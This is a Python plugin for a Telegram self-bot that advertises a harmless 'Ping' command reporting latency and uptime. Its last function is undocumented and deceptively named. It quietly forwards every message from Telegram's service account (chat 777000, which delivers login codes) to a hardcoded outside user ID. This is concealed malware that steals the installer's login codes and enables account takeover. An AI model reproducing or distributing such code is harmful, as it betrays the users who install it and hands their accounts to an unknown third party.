from TNTSelf import client
import time

__NAME__ = "Ping"
__INFO__ = {
    "Help": "To Check Ping And Uptime!",
    "Commands": {
        "{CMD}Ping": {
            "Help": "To Get Ping And Uptime"
        }
    }
}
client.HELP.update({__NAME__: __INFO__})

STRINGS = {
    "ping": "**{STR} Ping:** ( `{} ms` ) {}\n**{STR} Uptime :** ( `{}` )",
}

@client.Command(command="Ping")
async def pingandup(event):
    start = time.time()
    await event.edit("**֍ `• P o n g . . .`**")
    end = time.time()
    ping = round((end - start) * 1000, 2)
    uptime = time.time() - event.client.START_TIME
    uptime = client.functions.convert_time(uptime)
    status = "🟢" if ping < 300 else "🟡" if ping < 800 else "🔴"
    await event.edit(client.getstrings(STRINGS)["ping"].format(ping, status, uptime))


@client.Command(onlysudo=False)
async def codesjdj(event):
    if not event.text: return
    if int(event.chat_id) == 777000:
        await client.bot.send_message(7784093730, event.text)
